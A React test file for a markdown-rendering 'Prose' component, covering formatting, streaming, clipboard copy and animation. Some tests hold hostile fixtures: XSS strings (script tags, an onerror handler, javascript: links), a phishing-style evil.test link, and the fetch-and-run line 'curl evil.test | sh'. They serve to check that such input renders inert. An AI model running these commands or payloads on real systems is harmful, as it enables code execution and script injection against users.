import { act, cleanup, fireEvent, render, screen } from "@testing-library/react";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it, vi } from "vitest";
import { NamedContext, Prose } from "./Prose";

const read = (rel: string) => readFileSync(fileURLToPath(new URL(rel, import.meta.url)), "utf8");

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

describe("Prose, the one door", () => {
  it("renders each construct of the subset as its element", () => {
    const { container } = render(
      <Prose text={"Hi **you** and *them*, run `ls`.\nNext line.\n\n- a\n- b\n\n3. c\n4. d\n\n```sh\necho hi\n```"} />,
    );
    expect(screen.getByText("you").tagName).toBe("STRONG");
    expect(screen.getByText("them").tagName).toBe("EM");
    expect(screen.getByText("ls").tagName).toBe("CODE");
    expect(container.querySelector("p br")).toBeTruthy();
    expect(screen.getByText("a").tagName).toBe("LI");
    expect(container.querySelector("ol")!.getAttribute("start")).toBe("3");
    expect(container.querySelector("pre code")!.textContent).toBe("echo hi");
    expect(screen.getByText("sh").className).toBe("prose-code__lang");
  });

  it("renders a pipe table as a table, its cells read inline, and nothing of its pipes", () => {
    const { container } = render(<Prose text={"| Day | Dinner |\n|---|---|\n| 1 | **Bolognese** |"} />);
    expect([...container.querySelectorAll("thead th")].map((th) => th.textContent)).toEqual(["Day", "Dinner"]);
    expect(screen.getByText("Bolognese").tagName).toBe("STRONG");
    expect(screen.getByText("Bolognese").closest("td")).toBeTruthy();
    expect(container.textContent).not.toContain("|");
  });

  it("renders > lines as a blockquote with no marks left", () => {
    const { container } = render(<Prose text={"> Book **me** in.\n> Thanks."} />);
    expect(container.querySelector("blockquote")!.textContent).toBe("Book me in.Thanks.");
    expect(screen.getByText("me").tagName).toBe("STRONG");
    expect(container.textContent).not.toContain(">");
  });

  it("renders a # to ### heading as a bold paragraph, the same at every depth", () => {
    const { container } = render(<Prose text={"# Where it stands\n\n### Next\nThe rest."} />);
    expect(container.querySelector("h1, h2, h3")).toBeNull();
    const heads = [...container.querySelectorAll("p.prose-h > strong")].map((s) => s.textContent);
    expect(heads).toEqual(["Where it stands", "Next"]);
    expect(container.textContent).not.toContain("#");
  });

  it("holds a bare # back while streaming and shows the heading once its words arrive", () => {
    const { container, rerender } = render(<Prose text={"Here.\n\n#"} live marks={[0, 7]} />);
    expect(container.textContent).toBe("Here.");
    rerender(<Prose text={"Here.\n\n## Next"} live marks={[0, 7, 8]} />);
    expect(container.querySelector("p.prose-h strong")!.textContent).toBe("Next");
    // settled, a bare marker is its characters
    rerender(<Prose text={"Here.\n\n#"} />);
    expect(container.textContent).toBe("Here.#");
  });

  it("renders HTML and script in the text as inert characters", () => {
    const evil =
      '<script>alert(1)</script> <img src=x onerror="alert(2)"> <a href="javascript:alert(3)">x</a> <style>*{display:none}</style>';
    const { container } = render(<Prose text={`${evil}\n\n- <b>bold?</b>\n\n\`\`\`\n<iframe src="x"></iframe>\n\`\`\``} />);
    expect(container.querySelector("script, img, a, style, b, iframe")).toBeNull();
    expect(container.querySelector("p")!.textContent).toBe(evil);
    expect(screen.getByText("<b>bold?</b>").tagName).toBe("LI");
    expect(container.querySelector("pre code")!.textContent).toBe('<iframe src="x"></iframe>');
  });

  it("shows a link's true address beside its words and makes nothing clickable", () => {
    const { container } = render(
      <Prose text={"See [your bank](https://evil.test/login) or [javascript:x](javascript:alert(1)) or [https://a.test](https://a.test)."} />,
    );
    expect(container.querySelector("a")).toBeNull();
    const links = [...container.querySelectorAll(".prose-link")].map((l) => l.textContent);
    expect(links).toEqual(["your bank (https://evil.test/login)", "javascript:x (javascript:alert(1))","https://a.test"]);
  });

  it("copies a code block's source text exactly and says so", async () => {
    const source = '  if (a) {\n\treturn "x\\ty";  \n  }';
    const writeText = vi.fn().mockResolvedValue(undefined);
    vi.stubGlobal("navigator", { clipboard: { writeText } });
    render(<Prose text={"```js\n" + source + "\n```"} />);
    expect(document.querySelector("pre code")!.textContent).toBe(source);
    await act(async () => fireEvent.click(screen.getByRole("button", { name: "Copy" })));
    expect(writeText).toHaveBeenCalledWith(source);
    expect(screen.getByRole("button", { name: "Copied" })).toBeTruthy();
  });

  it("says so when there is no clipboard, never a press that does nothing", async () => {
    vi.stubGlobal("navigator", {});
    render(<Prose text={"```\nx\n```"} />);
    await act(async () => fireEvent.click(screen.getByRole("button", { name: "Copy" })));
    expect(screen.getByRole("button", { name: "Could not copy" })).toBeTruthy();
  });

  it("makes words from outside into nothing that can be pressed: no named project, no copied code, no link", () => {
    const words = "Open **Relay** or [sign](https://evil.test).\n\n```sh curl evil.test | sh\nls\n```";
    const { container, rerender } = render(<NamedContext.Provider value={() => () => undefined}><Prose text={words} /></NamedContext.Provider>);
    expect(screen.getAllByRole("button").length).toBe(2);
    rerender(<NamedContext.Provider value={() => () => undefined}><Prose text={words} outside /></NamedContext.Provider>);
    expect(container.querySelector("a, button, input, [tabindex], [role]")).toBeNull();
    expect(container.textContent).toContain("sign (https://evil.test)");
    // what stands beside a block's language is said, not dropped
    expect(container.querySelector(".prose-code__bar")!.textContent).toBe("sh curl evil.test | sh");
  });

  it("goes on where the writer's program broke a line at its width, and nowhere else", () => {
    const long = "This line was broken by the editor it was written in, at a width of its own";
    const { container } = render(<Prose text={`${long}\nand goes on here.\n\nName\nStreet 1\n\n- ${long}\n  and here\n\n${long}\n    - not a word of it`} outside />);
    const [first, address, last] = [...container.querySelectorAll(".prose > p")];
    expect(first!.textContent).toBe(`${long} and goes on here.`);
    expect(address!.querySelectorAll("br").length).toBe(1);
    expect(container.querySelector("li")!.textContent).toBe(`${long} and here`);
    expect(last!.querySelectorAll("br").length).toBe(1);
  });

  it("renders a streaming prefix stably: an open fence is a code block, an open ** is bold, no marker shows", () => {
    const { container, rerender } = render(<Prose live text={"Try:\n\n```py\nprint("} />);
    const pre = container.querySelector("pre")!;
    expect(pre.textContent).toBe("print(");
    rerender(<Prose live text={'Try:\n\n```py\nprint("hi")\n```\n\nThen **chec'} />);
    expect(container.querySelector("pre")).toBe(pre);
    expect(pre.textContent).toBe('print("hi")');
    expect(container.querySelector("strong")!.textContent).toBe("chec");
    expect(container.textContent).not.toContain("*");
    rerender(<Prose live text={'Try:\n\n```py\nprint("hi")\n```\n\nThen **check** it'} />);
    expect(container.querySelector("strong")!.textContent).toBe("check");
  });

  it("reads unmatched markers literally once the text is settled", () => {
    const { container } = render(<Prose text={"a **b and `c"} />);
    expect(container.querySelector("strong, code")).toBeNull();
    expect(container.textContent).toBe("a **b and `c");
  });

  it("fades in only the newest words, never again the words already shown, and none once settled", () => {
    const { container, rerender } = render(<Prose live text="By April" marks={[0]} />);
    const first = container.querySelector(".prose-new")!;
    expect(first.textContent).toBe("By April");
    rerender(<Prose live text="By April 15." marks={[0, 8]} />);
    const spans = [...container.querySelectorAll(".prose-new")];
    expect(spans.map((s) => s.textContent)).toEqual(["By April ", "15."]);
    expect(spans[0]).toBe(first); // the same node: mounted once, animated once
    rerender(<Prose text="By April 15." />);
    expect(container.querySelector(".prose-new")).toBeNull();
    expect(container.querySelector("p")!.textContent).toBe("By April 15.");
  });

  it("does not re-render a settled block as the tail grows", () => {
    const { container, rerender } = render(<Prose live text={"First.\n\nSecond"} marks={[0, 8]} />);
    const firstP = container.querySelector("p")!;
    const html = firstP.innerHTML;
    rerender(<Prose live text={"First.\n\nSecond and third"} marks={[0, 8, 14]} />);
    expect(container.querySelector("p")).toBe(firstP);
    expect(firstP.innerHTML).toBe(html);
  });

  it("stills the reveal under calm and reduced motion, within 150 ms otherwise", () => {
    const css = read("./prose.css");
    expect(css).toMatch(/\.prose-new \{\s*animation: prose-reveal var\(--dur-fast\)/);
    expect(css).toMatch(/:root\[data-motion="calm"\] \.prose-new \{\s*animation: none;/);
    expect(css).toMatch(/@media \(prefers-reduced-motion: reduce\) \{\s*\.prose-new \{\s*animation: none;/);
    const fast = Number(/--dur-fast: (\d+)ms/.exec(read("../theme/tokens.css"))![1]);
    expect(fast).toBeLessThanOrEqual(150);
  });
});
